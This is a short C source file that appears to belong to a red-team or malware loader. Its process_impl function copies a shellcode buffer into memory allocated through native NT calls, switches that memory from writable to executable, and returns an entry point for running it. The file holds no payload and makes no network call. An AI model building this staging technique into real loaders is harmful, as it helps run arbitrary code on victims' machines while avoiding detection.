#include "Windows.h"
#include "process.h"
#include "lib/cstdlib.h"
#include "lib/hooks.h"
#include "lib/log.h"
#include "lib/winapi.h"

static void process_cleanup(PVOID base_address, Result r) {
    if (RESULT_FAILED(r) && base_address) {
        SIZE_T sz = 0;
        NtFreeVirtualMemory(xGetCurrentProcess(), &base_address, &sz, MEM_RELEASE);
    }
}

Result process_impl(PInstance inst, PBYTE binary, SIZE_T bin_len, PBYTE *entry_point, PVOID *mapped_address, SIZE_T *mapped_length) {
    Result r;
    PVOID base_address = NULL;
    SIZE_T alloc_size = bin_len;
    DWORD old_protect;

    DINFO("Processing shellcode (%I64u bytes)", (unsigned long long)bin_len);

    NTSTATUS nt = NtAllocateVirtualMemory(xGetCurrentProcess(), &base_address, 0, &alloc_size, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    if (nt != 0) {
        r = RESULT_NTAPI(nt, "NtAllocateVirtualMemory");
        goto cleanup;
    }

    mem_cpy(base_address, binary, bin_len);

    SIZE_T prot_size = bin_len;
    nt = NtProtectVirtualMemory(xGetCurrentProcess(), &base_address, &prot_size, PAGE_EXECUTE_READ, &old_protect);
    if (nt != 0) {
        r = RESULT_NTAPI(nt, "NtProtectVirtualMemory");
        goto cleanup;
    }

    *entry_point = (PBYTE)base_address;
    *mapped_address = base_address;
    *mapped_length = prot_size;
    DSUCC("Shellcode prepared. Entry: 0x%p", *entry_point);
    r = RESULT_OK;

cleanup:
    process_cleanup(base_address, r);
    return r;
}
